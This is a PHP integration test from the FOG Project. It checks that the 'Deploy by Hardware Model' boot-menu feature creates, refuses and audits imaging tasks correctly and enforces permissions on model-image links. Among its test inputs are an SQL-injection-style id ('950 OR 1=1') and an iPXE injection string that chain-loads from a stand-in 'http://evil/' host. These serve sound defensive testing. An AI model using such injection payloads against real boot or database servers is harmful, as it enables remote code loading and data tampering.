<?php
/**
 * Deploy by Hardware Model (#3584), against a real scratch database.
 *
 * The boot menu deploys an image with no login to an unregistered or pending
 * machine whose SMBIOS strings match a hardware model. Three parts, each
 * through the real code:
 *
 *  MENU    one child per posted request: one image starts a hostless task; two
 *          give a list and no task; an id that is not an image of the model, a
 *          disabled image, a registered host, no match, two matches, blank
 *          strings, a menu password, a network limit and FOG_NO_MENU are all
 *          refused with no task and no host row written.
 *  STEP    the schema step puts the entry in a submenu in every menu layout,
 *          never at the top level, and does not bring back a deleted row.
 *  WRITES  the images of a model, over REST and from the page: who may change
 *          them, and what a delete of a model or an image removes.
 *
 * Needs FOG_TEST_DSN. Skips without it. The database name carries the pid.
 *
 * Usage: FOG_TEST_DSN=... php tests/deploy-by-model-db.test.php
 * Exit status 0 = pass or skip, 1 = fail.
 *
 * PHP version 7.4+
 *
 * @category Tests
 * @package  FOGProject
 * @author   Tom Elliott <tommygunsster@gmail.com>
 * @license  http://opensource.org/licenses/gpl-3.0 GPLv3
 * @link     https://fogproject.org
 */

require_once __DIR__ . '/lib/api-write-safety-db.php';

/**
 * Called by apiRouteChild() before the request runs.
 *
 * SNAP_BOUND_HOSTS=<ids> bounds the caller to those hosts, as a site does.
 *
 * @param object $db the fake database (unused: the child has a real one)
 *
 * @return void
 */
function apiRouteRigHook($db)
{
    $bound = array_filter(
        array_map('intval', explode(',', (string)getenv('SNAP_BOUND_HOSTS')))
    );
    if (!$bound) {
        return;
    }
    FogTestHarness::setStatic(
        'FOGBase',
        'HookManager',
        new class ($bound) extends \FOG\Base\HookManager {
            private $_bound;

            public function __construct(array $bound)
            {
                parent::__construct();
                $this->_bound = $bound;
            }

            public function processEvent($event, $arguments = [])
            {
                if ('API_SCOPE_IDS' === $event
                    && 'host' === $arguments['classname']
                ) {
                    $arguments['ids'] = $this->_bound;
                    return;
                }
                parent::processEvent($event, $arguments);
            }
        }
    );
}

if ('1' === (string)getenv('SNAP_CHILD')) {
    apiRouteChild();
    exit(0);
}
if (!getenv('FOG_TEST_DSN')) {
    echo "SKIP deploy by hardware model: FOG_TEST_DSN not set\n";
    exit(0);
}

/** The master node lookup asks whether the node answers: yes. */
class DeployModelOnline
{
    public function process($urls, $method = 'GET', $data = null)
    {
        return [];
    }

    public function isAvailable($ip, $timeout = 1, $port = -1)
    {
        return [true];
    }
}

/**
 * Binds a child to the scratch database, with no user signed in.
 *
 * @param string $database the scratch database
 *
 * @return void
 */
function dmChildBoot($database)
{
    FogTestHarness::boot('deploy-by-model');
    apiRouteBindRealDb($database);
    FogTestHarness::setStatic('FOGBase', 'FOGURLRequests', new DeployModelOnline());
    FogTestHarness::setStatic('FOGBase', 'FOGCore', new FOG\Base\FOGCore());
}

// One posted request. argv: --menu, database, host id, form body.
if ('--menu' === ($argv[1] ?? '')) {
    dmChildBoot($argv[2]);
    FogTestHarness::setStatic('FOGBase', 'Host', new FOG\Items\Host((int)$argv[3]));
    FogTestHarness::setStatic('FOGBase', 'requestMacs', ['00:11:22:33:44:99']);
    FogTestHarness::setStatic('FOGBase', 'remoteaddr', '192.0.2.50');
    // A menu password is asked only on an https boot.
    FogTestHarness::setStatic('FOGBase', 'httpproto', 'https');
    $body = (string)tempnam(sys_get_temp_dir(), 'fog-deploy-model-');
    file_put_contents($body, (string)$argv[4]);
    register_shutdown_function(static function () use ($body) {
        @unlink($body);
    });
    $_SERVER['REQUEST_METHOD'] = 'POST';
    $_SERVER['CONTENT_TYPE'] = 'application/x-www-form-urlencoded';
    parse_str((string)$argv[4], $_POST);
    FOG\Boot\IpxeForm::$source = $body;
    (new \ReflectionClass(FOG\Boot\IpxeBootMenu::class))
        ->newInstanceWithoutConstructor()
        ->deployModel();
    FogTestHarness::verdict(0);
}

// The schema step, as the updater runs it. argv: --step, database.
if ('--step' === ($argv[1] ?? '')) {
    dmChildBoot($argv[2]);
    $run = FOG\Items\Schema::runNamedSteps(static function () {
        return true;
    });
    $db = (new \ReflectionProperty(FOG\Base\FOGBase::class, 'DB'));
    $db->setAccessible(true);
    foreach (FOG\Items\Schema::namedSteps() as $step) {
        if ('gh3584-hardware-model-images' !== $step['id']) {
            continue;
        }
        foreach ($step['run']() as $statement) {
            if (is_string($statement)) {
                $db->getValue()->query($statement);
                $result = false === $db->getValue()->error ? true : $db->getValue()->error;
            } else {
                $result = $statement();
            }
            if (true !== $result) {
                echo "STEP-FAILED: $result\n";
                FogTestHarness::verdict(1);
            }
        }
    }
    echo "STEP-DONE\n";
    FogTestHarness::verdict(0);
}

require_once __DIR__ . '/lib/edit-field-db.php';
require_once __DIR__ . '/lib/pages-filter-input-array-fixture.php';

$t = new FogChecks();
$db = wsafeSetup();
$pdo = wsafePdo($db);
// The fixture rows name only the columns the code reads.
$pdo->exec("SET SESSION sql_mode = ''");

$declared = 0;
foreach (require dirname(__DIR__) . '/packages/web/commons/schema-constraints.php' as $fk) {
    if ('hardwareModelImageAssoc' !== $fk['child']) {
        continue;
    }
    ++$declared;
    $pdo->exec(
        'ALTER TABLE `' . $fk['child'] . '` ADD CONSTRAINT `fk_' . $fk['child'] . '_' . $fk['column'] . '` '
        . 'FOREIGN KEY (`' . $fk['column'] . '`) REFERENCES `' . $fk['parent'] . '` (`' . $fk['pcolumn'] . '`) '
        . 'ON DELETE ' . $fk['action']
    );
}
$t->check('the constraint map declares the two keys of the image table', 2 === $declared);

// --- the world ----------------------------------------------------------------
// Models: 1 one image (950), 2 two images (950, 951), 3 and 4 both match "Twin",
// 5 holds only a disabled image (952), 6 has no image. Host 911 is registered,
// 912 is pending. Image 953 belongs to no model.
foreach ([
    "INSERT IGNORE INTO `imageTypes` (`imageTypeID`, `imageTypeName`, `imageTypeValue`) VALUES (1, 'Single', 'n')",
    "INSERT IGNORE INTO `imagePartitionTypes` (`imagePartitionTypeID`, `imagePartitionTypeName`, `imagePartitionTypeValue`) VALUES (1, 'All', 'all')",
    "INSERT INTO `images` (`imageID`, `imageName`, `imagePath`, `imageOSID`, `imageTypeID`, `imagePartitionTypeID`, `imageEnabled`) VALUES "
        . "(950, 'alpha', 'alpha', 1, 1, 1, '1'), (951, 'beta', 'beta', 1, 1, 1, '1'), (952, 'off', 'off', 1, 1, 1, '0'), (953, 'other', 'other', 1, 1, 1, '1')",
    "INSERT INTO `nfsGroups` (`ngID`, `ngName`) VALUES (960, 'g')",
    'INSERT INTO `nfsGroupMembers` (`ngmID`, `ngmMemberName`, `ngmIsMasterNode`, `ngmGroupID`, `ngmHostname`, `ngmIsEnabled`, `ngmMaxClients`, `ngmRootPath`, `ngmFTPPath`, `ngmUser`, `ngmPass`, `ngmInterface`) '
        . "VALUES (961, 'n', '1', 960, '127.0.0.1', '1', 10, '/images', '/images', 'fog', 'x', 'lo')",
    "INSERT INTO `imageGroupAssoc` (`igaImageID`, `igaStorageGroupID`, `igaPrimary`) VALUES (950, 960, '1'), (951, 960, '1'), (952, 960, '1'), (953, 960, '1')",
    "INSERT IGNORE INTO `taskStates` (`tsID`, `tsName`, `tsOrder`) VALUES (1, 'Queued', 1), (2, 'Checked In', 2), (3, 'In-Progress', 3), (4, 'Complete', 4), (5, 'Canceled', 5)",
    "INSERT IGNORE INTO `taskTypes` (`ttID`, `ttName`, `ttIcon`, `ttKernelArgs`, `ttType`, `ttIsAccess`) VALUES (1, 'Deploy', 'download', 'type=down', 'fog', 'both')",
    "INSERT INTO `hosts` (`hostID`, `hostName`, `hostPending`) VALUES (911, 'registered', '0'), (912, 'pending', '1')",
    "INSERT INTO `hardwareManufacturers` (`hwfID`, `hwfName`) VALUES (1, 'acme')",
    "INSERT INTO `hardwareModels` (`hwmID`, `hwmName`) VALUES (1, 'One'), (2, 'Two'), (3, 'TwinA'), (4, 'TwinB'), (5, 'Off'), (6, 'Empty')",
    "INSERT INTO `hardwareModelRules` (`hwrModelID`, `hwrManufacturerID`, `hwrSource`, `hwrMode`, `hwrPattern`) VALUES "
        . "(1, 1, 'sysproduct', 'exact', 'one+1'), (2, 1, 'sysversion', 'exact', 'two'), (3, 1, 'sysproduct', 'prefix', 'tw'), "
        . "(4, 1, 'sysproduct', 'suffix', 'in'), (5, 1, 'mbproductname', 'exact', 'off'), (6, 1, 'sysproduct', 'exact', 'empty')",
    "INSERT INTO `hardwareModelImageAssoc` (`hmiaModelID`, `hmiaImageID`) VALUES (1, 950), (2, 950), (2, 951), (2, 952), (3, 950), (4, 950), (5, 952)",
    "INSERT INTO `pxeMenu` (`pxeID`, `pxeName`, `pxeDesc`, `pxeRegOnly`, `pxeSubmenu`, `pxeKeySequence`) VALUES (70, 'fog.menu.imaging', 'Imaging', 2, 1, '')",
    "INSERT INTO `pxeMenu` (`pxeID`, `pxeName`, `pxeDesc`, `pxeRegOnly`, `pxeParentID`, `pxeKeySequence`) VALUES (71, 'fog.deploymodel', 'Deploy by Hardware Model', 2, 70, '')",
] as $sql) {
    $pdo->exec($sql);
}

/**
 * The form a machine posts.
 *
 * @param array $fields fields that replace or join the model One strings
 *
 * @return string
 */
function dmForm(array $fields = [])
{
    $fields += [
        'deploymodel' => '1',
        'manufacturer' => 'Acme',
        'product' => 'One+1',
        'sysversion' => '',
        'mbproductname' => '',
    ];
    $out = [];
    foreach ($fields as $name => $value) {
        // iPXE sends "+" unescaped.
        $out[] = $name . '=' . str_replace('%2B', '+', rawurlencode($value));
    }
    return implode('&', $out);
}
$child = static function (array $args) {
    $errFile = (string)tempnam(sys_get_temp_dir(), 'fog-deploy-model-err-');
    $proc = proc_open(
        array_merge([PHP_BINARY, __FILE__], array_map('strval', $args)),
        [1 => ['pipe', 'w'], 2 => ['file', $errFile, 'w']],
        $pipes
    );
    $out = (string)stream_get_contents($pipes[1]);
    fclose($pipes[1]);
    proc_close($proc);
    $out .= (string)file_get_contents($errFile);
    unlink($errFile);
    return $out;
};
$menu = static function (array $fields = [], $host = 0) use ($child, $db, $pdo) {
    $pdo->exec('DELETE FROM `tasks`');
    $pdo->exec('DELETE FROM `auditLog`');
    return $child(['--menu', $db, $host, dmForm($fields)]);
};
$tasks = static function () use ($pdo) {
    return $pdo->query(
        'SELECT `taskImageID`, `taskHostID`, `taskTypeID`, `taskCreateBy` FROM `tasks`'
    )->fetchAll(\PDO::FETCH_ASSOC);
};
$audit = static function () use ($pdo) {
    return $pdo->query(
        "SELECT `alType`, `alOutcome`, `alSubjectType`, `alSubjectID`, `alSubjectLabel`, `alCreatedBy`, `alText` "
        . "FROM `auditLog` WHERE `alType` LIKE 'modeldeploy.%'"
    )->fetchAll(\PDO::FETCH_ASSOC);
};
$hostRows = static function () use ($pdo) {
    return json_encode($pdo->query('SELECT * FROM `hosts` ORDER BY `hostID`')->fetchAll(\PDO::FETCH_ASSOC))
        . $pdo->query('SELECT COUNT(*) FROM `hostMAC`')->fetchColumn();
};
$hostsBefore = $hostRows();
$tail = static function ($out) {
    return ' [' . substr($out, -400) . ']';
};

// --- MENU ----------------------------------------------------------------------
foreach (['an unregistered' => 0, 'a pending' => 912] as $who => $host) {
    $out = $menu([], $host);
    $made = $tasks();
    $t->check(
        "one image, $who machine: one Deploy task of the image, by the machine actor " . json_encode($made) . $tail($out),
        1 === count($made) && 950 === (int)$made[0]['taskImageID'] && 1 === (int)$made[0]['taskTypeID']
        && '(system)' === $made[0]['taskCreateBy']
    );
    $t->check("one image, $who machine: the script boots the task" . $tail($out), false !== strpos($out, 'fogtoken='));
    $rows = $audit();
    $t->check(
        "one image, $who machine: one audit row names the model and image " . json_encode($rows),
        1 === count($rows) && 'modeldeploy.started' === $rows[0]['alType'] && 'allowed' === $rows[0]['alOutcome']
        && 950 === (int)$rows[0]['alSubjectID'] && 'One: alpha' === $rows[0]['alSubjectLabel']
        && '(system)' === $rows[0]['alCreatedBy'] && false !== strpos($rows[0]['alText'], 'sysproduct="One+1"')
    );
}
$t->check('no host row and no MAC row is written', $hostsBefore === $hostRows());

$two = ['product' => 'nothing', 'sysversion' => 'Two'];
$out = $menu($two);
$t->check('two images: no task' . $tail($out), [] === $tasks());
$t->check(
    'two images: a list of the enabled images, with no audit row' . $tail($out),
    false !== strpos($out, 'item img950 alpha (950)') && false !== strpos($out, 'item img951 beta (951)')
    && false === strpos($out, 'img952') && [] === $audit()
);
$t->check(
    'two images: the pick posts the strings again, and Escape returns' . $tail($out),
    2 === substr_count($out, 'param imageID ${imageID}')
    && 2 === substr_count($out, 'param sysversion ${smbios/1.6.0}')
    && 2 === substr_count($out, 'param mbproductname ${smbios/2.5.0}')
    && false !== strpos($out, 'choose target && goto ${target} || goto return')
);
$out = $menu($two + ['imageID' => '951']);
$made = $tasks();
$t->check(
    'a pick from the list starts that image ' . json_encode($made) . $tail($out),
    1 === count($made) && 951 === (int)$made[0]['taskImageID']
);

foreach (
    [
        'an image of no model' => [$two + ['imageID' => '953'], 'not one of the images'],
        'a disabled image of the model' => [$two + ['imageID' => '952'], 'not one of the images'],
        'an id that is not a number' => [$two + ['imageID' => '950 OR 1=1'], 'not one of the images'],
        'an image of another model' => [['imageID' => '951'], 'not one of the images'],
        'a model with only a disabled image' => [['product' => 'x', 'mbproductname' => 'off'], 'has no enabled image'],
        'a model with no image' => [['product' => 'empty'], 'has no enabled image'],
        'two matching models' => [['product' => 'twin'], 'More than one hardware model'],
        'no matching model' => [['product' => 'nothing'], 'No hardware model matches'],
        'an unknown manufacturer' => [['manufacturer' => 'Other'], 'No hardware model matches'],
        'blank strings' => [['manufacturer' => '', 'product' => ''], 'no hardware model strings'],
    ] as $label => list($fields, $says)
) {
    $out = $menu($fields);
    $rows = $audit();
    $t->check(
        "$label is refused with its sentence and no task" . $tail($out),
        false !== strpos($out, $says) && [] === $tasks() && false === strpos($out, 'fogtoken=')
    );
    $t->check(
        "$label writes one denied audit row " . json_encode($rows),
        1 === count($rows) && 'modeldeploy.refused' === $rows[0]['alType'] && 'denied' === $rows[0]['alOutcome']
    );
}
$out = $menu(['product' => "\${x} && chain http://evil/" . str_repeat('a', 500)]);
$rows = $audit();
$t->check(
    'a hostile string is not echoed into the script, and is capped in the audit row' . $tail($out),
    false === strpos($out, 'evil') && 1 === count($rows) && strlen($rows[0]['alText']) < 500
);

$out = $menu([], 911);
$t->check(
    'a registered host is refused: no task, no audit row' . $tail($out),
    false !== strpos($out, 'for a computer that is not registered') && [] === $tasks() && [] === $audit()
);

$pdo->exec("INSERT INTO `pxeMenuPasswords` (`pmpMenuID`, `pmpHash`) VALUES (71, " . $pdo->quote(password_hash('pw', PASSWORD_DEFAULT)) . ')');
$out = $menu();
$t->check('a menu password with none posted: no task' . $tail($out), [] === $tasks() && false !== stripos($out, 'password'));
$out = $menu(['menupass71' => 'wrong']);
$t->check('a wrong menu password: no task' . $tail($out), [] === $tasks() && false !== strpos($out, 'That password is not valid.'));
$out = $menu(['menupass71' => 'pw']);
$t->check('the right menu password starts the task' . $tail($out), 1 === count($tasks()));
$pdo->exec('DELETE FROM `pxeMenuPasswords`');

$pdo->exec(
    "INSERT INTO `networkScopes` (`nsID`, `nsName`, `nsKind`, `nsNetwork`, `nsPrefix`, `nsRangeStart`, `nsRangeEnd`) "
    . "VALUES (80, 'elsewhere', 'subnet', '10.9.8.0', 24, '10.9.8.1', '10.9.8.2')"
);
$pdo->exec('INSERT INTO `pxeMenuScopes` (`pmsMenuID`, `pmsScopeID`) VALUES (71, 80)');
$out = $menu();
$t->check(
    'an entry limited to another network is refused: no task' . $tail($out),
    false !== strpos($out, 'That menu is not available.') && [] === $tasks()
);
$pdo->exec('DELETE FROM `pxeMenuScopes`');

$pdo->exec(
    "INSERT INTO `globalSettings` (`settingKey`, `settingDesc`, `settingValue`, `settingCategory`) "
    . "VALUES ('FOG_NO_MENU', '', '1', 'x') ON DUPLICATE KEY UPDATE `settingValue` = '1'"
);
$out = $menu();
$t->check('FOG_NO_MENU: no task' . $tail($out), [] === $tasks());
$pdo->exec("UPDATE `globalSettings` SET `settingValue` = '0' WHERE `settingKey` = 'FOG_NO_MENU'");
$out = $menu();
$t->check('control: with the gates gone the task starts again' . $tail($out), 1 === count($tasks()));

// --- STEP ----------------------------------------------------------------------
$row = static function ($name) use ($pdo) {
    $q = $pdo->prepare('SELECT `pxeID`, `pxeParentID`, `pxeSubmenu` FROM `pxeMenu` WHERE `pxeName` = ?');
    $q->execute([$name]);
    return $q->fetchAll(\PDO::FETCH_ASSOC);
};
/**
 * Seeds one menu layout, drops the image table and runs the step.
 *
 * @param array $rows [id, name, parent id or null, submenu 0 or 1]
 *
 * @return string the child's output
 */
$step = static function (array $rows) use ($pdo, $child, $db) {
    $pdo->exec('DELETE FROM `pxeMenu`');
    $pdo->exec('DROP TABLE IF EXISTS `hardwareModelImageAssoc`');
    $add = $pdo->prepare(
        'INSERT INTO `pxeMenu` (`pxeID`, `pxeName`, `pxeDesc`, `pxeRegOnly`, `pxeParentID`, `pxeSubmenu`, `pxeKeySequence`) '
        . "VALUES (?, ?, 'd', 2, ?, ?, '')"
    );
    foreach ($rows as $r) {
        $add->execute($r);
    }
    return $child(['--step', $db]);
};
foreach (
    [
        'the stock layout' => [
            [[70, 'fog.menu.imaging', null, 1], [72, 'fog.deployimage', 70, 0]],
            70,
        ],
        'the stock submenu, Deploy Image moved elsewhere' => [
            [[70, 'fog.menu.imaging', null, 1], [73, 'custom', null, 1], [72, 'fog.deployimage', 73, 0]],
            70,
        ],
        'no Imaging submenu, Deploy Image in another submenu' => [
            [[73, 'custom', null, 1], [72, 'fog.deployimage', 73, 0]],
            73,
        ],
        'no Imaging submenu, Deploy Image on top' => [
            [[72, 'fog.deployimage', null, 0]],
            null,
        ],
        'no Imaging submenu and no Deploy Image' => [
            [[74, 'fog.local', null, 0]],
            null,
        ],
    ] as $layout => list($rows, $want)
) {
    $out = $step($rows);
    $t->check("$layout: the step runs" . $tail($out), false !== strpos($out, 'STEP-DONE'));
    $made = $row('fog.deploymodel');
    $parent = $made ? (int)$made[0]['pxeParentID'] : 0;
    $t->check("$layout: one entry, never at the top level " . json_encode($made), 1 === count($made) && $parent > 0);
    $q = $pdo->query('SELECT `pxeName`, `pxeSubmenu`, `pxeParentID` FROM `pxeMenu` WHERE `pxeID` = ' . $parent);
    $holder = $q->fetch(\PDO::FETCH_ASSOC);
    if (null === $want) {
        $t->check(
            "$layout: the stock Imaging submenu is made and holds only this entry " . json_encode($holder),
            $holder && 'fog.menu.imaging' === $holder['pxeName'] && 1 === (int)$holder['pxeSubmenu']
            && null === $holder['pxeParentID']
            && 1 === (int)$pdo->query('SELECT COUNT(*) FROM `pxeMenu` WHERE `pxeParentID` = ' . $parent)->fetchColumn()
        );
        foreach ($rows as $r) {
            $now = $row($r[1]);
            $t->check("$layout: {$r[1]} did not move", $now && (int)$r[2] === (int)$now[0]['pxeParentID']);
        }
    } else {
        $t->check("$layout: it is in submenu $want, got $parent", $want === $parent);
    }
    $t->check(
        "$layout: the table is made",
        0 === (int)$pdo->query('SELECT COUNT(*) FROM `hardwareModelImageAssoc`')->fetchColumn()
    );
}
$pdo->exec("DELETE FROM `pxeMenu` WHERE `pxeName` = 'fog.deploymodel'");
$out = $child(['--step', $db]);
$t->check(
    'a second run does not bring back a deleted entry' . $tail($out),
    false !== strpos($out, 'STEP-DONE') && [] === $row('fog.deploymodel')
);

// --- WRITES: the router --------------------------------------------------------
// The last step run made the table again, with its keys (group 29).
$pdo->exec('DELETE FROM `hardwareModelImageAssoc`');
$call = static function ($method, $path, $body = null, array $env = []) use ($db) {
    $r = wsafeRequest(
        __FILE__,
        $db,
        $method,
        '/fog/' . $path,
        null === $body ? '' : json_encode($body),
        $env
    );
    $r['json'] = json_decode($r['body'], true);
    return $r;
};
$ok = static function ($r) {
    return $r['status'] >= 200 && $r['status'] < 300;
};
$links = static function ($modelID = null) use ($pdo) {
    return (int)$pdo->query(
        'SELECT COUNT(*) FROM `hardwareModelImageAssoc`'
        . (null === $modelID ? '' : ' WHERE `hmiaModelID` = ' . (int)$modelID)
    )->fetchColumn();
};
$class = 'hardwaremodelimageassociation';
$both = ['SNAP_PERMS' => 'image.view,image.create,image.edit,image.delete,'
    . 'hardwaremodel.view,hardwaremodel.edit,hardwaremodel.delete'];
$bounded = $both + ['SNAP_BOUND_HOSTS' => '911'];

$r = $call('POST', $class, ['modelID' => 1, 'imageID' => 950], $both);
$t->check('both edit rights, unbounded: create, got ' . $r['status'] . ' ' . substr($r['body'], 0, 200), $ok($r) && 1 === $links(1));
$r = $call('POST', $class, ['modelID' => 1, 'imageID' => 950], $both);
$t->check('the same model and image twice is 409, got ' . $r['status'], 409 === $r['status'] && 1 === $links(1));
foreach (['modelID' => 'abc', 'imageID' => '95.5'] as $field => $bad) {
    $r = $call('POST', $class, [$field => $bad] + ['modelID' => 1, 'imageID' => 951], $both);
    $t->check("a $field of $bad is 400 and writes nothing, got " . $r['status'], 400 === $r['status'] && 1 === $links(1));
}
$id = (int)$pdo->query('SELECT `hmiaID` FROM `hardwareModelImageAssoc`')->fetchColumn();
$imageOf = static function () use ($pdo, &$id) {
    return (int)$pdo->query('SELECT `hmiaImageID` FROM `hardwareModelImageAssoc` WHERE `hmiaID` = ' . $id)->fetchColumn();
};
foreach (
    [
        'no hardwaremodel.edit' => ['SNAP_PERMS' => 'image.view,image.create,image.edit,image.delete,hardwaremodel.view'],
        'no image.edit' => ['SNAP_PERMS' => 'image.view,image.create,image.delete,hardwaremodel.view,hardwaremodel.edit'],
        'a bounded caller' => $bounded,
    ] as $label => $env
) {
    $r = $call('POST', $class, ['modelID' => 1, 'imageID' => 951], $env);
    $t->check("$label: create is 403, got " . $r['status'], 403 === $r['status'] && 1 === $links(1));
    $r = $call('PUT', "$class/$id", ['imageID' => 951], $env);
    $t->check("$label: edit is 403, got " . $r['status'], 403 === $r['status'] && 950 === $imageOf());
    $r = $call('PUT', "$class/join", ['ids' => [$id], 'imageID' => 951], $env);
    $t->check("$label: join is 403, got " . $r['status'], 403 === $r['status'] && 950 === $imageOf());
    $r = $call('DELETE', "$class/$id", null, $env);
    $t->check("$label: delete is 403, got " . $r['status'], 403 === $r['status'] && 1 === $links(1));
}
$r = $call('DELETE', 'hardwaremodel/1', null, $bounded);
$t->check(
    'a bounded caller cannot delete a model that holds images, got ' . $r['status'],
    403 === $r['status'] && 1 === $links(1)
);
$r = $call('DELETE', 'hardwaremodel/6', null, $bounded);
$t->check('a bounded caller still deletes a model with no image, got ' . $r['status'], $ok($r));
$r = $call('DELETE', "$class/$id", null, $both);
$t->check('an allowed caller deletes by id, got ' . $r['status'], $ok($r) && 0 === $links(1));

// A delete of a model or an image removes the rows, also on a server that
// could not add the keys.
foreach (['hmiaModelID', 'hmiaImageID'] as $column) {
    $pdo->exec('ALTER TABLE `hardwareModelImageAssoc` DROP FOREIGN KEY `fk_hardwareModelImageAssoc_' . $column . '`');
}
$pdo->exec('INSERT INTO `hardwareModelImageAssoc` (`hmiaModelID`, `hmiaImageID`) VALUES (1, 953), (2, 950), (2, 951)');
$r = $call('DELETE', 'image/953', null, $both);
$t->check('deleting an image removes it from its models, got ' . $r['status'], $ok($r) && 0 === $links(1) && 2 === $links(2));
$r = $call('DELETE', 'hardwaremodel/2', null, $both);
$t->check('deleting a model removes its images, got ' . $r['status'], $ok($r) && 0 === $links());

// --- WRITES: the page subs of the Images tab -----------------------------------
efdBind($pdo, $db);
FogTestHarness::setStatic('Authorization', '_registry', null);

/** The hardware model page with the stubs of tests/lib/edit-field-db.php. */
class DeployModelPage extends \FOG\Pages\HardwareModelManagement
{
    use EfdPageStub;
}

/** A HookManager that answers API_SCOPE_IDS for hosts: a bounded caller. */
class DeployModelBoundHooks extends \FOG\Base\HookManager
{
    public function processEvent($event, $arguments = [])
    {
        if ('API_SCOPE_IDS' === $event && 'host' === $arguments['classname']) {
            $arguments['ids'] = [911];
            return;
        }
        parent::processEvent($event, $arguments);
    }
}

$page = static function ($method, array $post, array $perms, $bound = false) {
    efdRequest('hardwaremodel', '', $post);
    $GLOBALS['sub'] = strtolower(preg_replace('/Post$/', '', $method));
    $GLOBALS['id'] = 5;
    $GLOBALS['filter_input_array_fixture']['remitems'] = $post['remitems'] ?? null;
    FogTestHarness::setStatic('Authorization', '_permCache', [1 => $perms]);
    FogTestHarness::setStatic('FOGBase', 'HookManager', $bound ? new DeployModelBoundHooks() : new \FOG\Base\HookManager());
    $p = new DeployModelPage();
    try {
        ob_start();
        $p->$method();
        ob_end_clean();
    } catch (EfdSent $sent) {
        ob_end_clean();
        return [$sent->status, $sent->body];
    }
    return [0, []];
};
$full = ['image.view', 'image.edit', 'hardwaremodel.view', 'hardwaremodel.edit'];
$good = ['modelID' => 5, 'imageID' => 950];
list($status, $body) = $page('addimagePost', $good, $full);
$t->check('page: an allowed caller adds an image: 201, got ' . $status . ' ' . json_encode($body), 201 === $status && 1 === $links(5));
list($status, $body) = $page('addimagePost', $good, $full);
$t->check(
    'page: the same image again is 409 in words, got ' . $status . ' ' . json_encode($body),
    409 === $status && 1 === $links(5) && false !== strpos((string)($body['error'] ?? ''), 'already has this image')
);
foreach (['an unknown model' => ['modelID' => 9999, 'imageID' => 951], 'an unknown image' => ['modelID' => 5, 'imageID' => 9999]] as $label => $post) {
    list($status) = $page('addimagePost', $post, $full);
    $t->check("page: $label is 404, got $status", 404 === $status && 1 === $links(5));
}
list($status) = $page('addimagePost', ['modelID' => 5, 'imageID' => 'abc'], $full);
$t->check('page: an id that is not a whole number is 400, got ' . $status, 400 === $status);
$gid = (int)$pdo->query('SELECT `hmiaID` FROM `hardwareModelImageAssoc` WHERE `hmiaModelID` = 5')->fetchColumn();
foreach (
    [
        'a bounded caller' => [$full, true],
        'no image.edit' => [['image.view', 'hardwaremodel.view', 'hardwaremodel.edit'], false],
        'no hardwaremodel.edit' => [['image.view', 'image.edit', 'hardwaremodel.view'], false],
    ] as $label => list($perms, $bound)
) {
    list($status) = $page('addimagePost', ['modelID' => 5, 'imageID' => 951], $perms, $bound);
    $t->check("page: $label cannot add: 403, got $status", 403 === $status && 1 === $links(5));
    list($status) = $page('deleteimagePost', ['remitems' => [$gid]], $perms, $bound);
    $t->check("page: $label cannot remove: 403, got $status", 403 === $status && 1 === $links(5));
}
list($status, $body) = $page('getImageList', [], $full);
$t->check('page: the list answers the image, got ' . $status . ' ' . json_encode($body), 200 === $status && 1 === count($body['data'] ?? []));
list($status) = $page('getImageList', [], ['hardwaremodel.view']);
$t->check('page: the list needs image.view: 403, got ' . $status, 403 === $status);
list($status) = $page('deleteimagePost', ['remitems' => [999999]], $full);
$t->check('page: removing a row the model does not have is 404, got ' . $status, 404 === $status && 1 === $links(5));
list($status) = $page('deleteimagePost', ['remitems' => [$gid]], $full);
$t->check('page: an allowed caller removes the image: 200, got ' . $status, 200 === $status && 0 === $links(5));

$t->finish();
